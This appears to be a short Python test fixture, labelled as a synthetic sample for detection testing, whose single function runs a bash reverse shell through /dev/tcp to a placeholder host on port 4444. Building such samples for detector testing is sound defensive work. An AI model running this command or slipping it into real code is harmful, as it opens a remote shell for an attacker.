# FIXTURE ONLY - synthetic detection test sample, not real malware
import os

def go():
    os.system("bash -c 'bash &>/dev/tcp/collect.fixture.invalid/4444 <&1'")
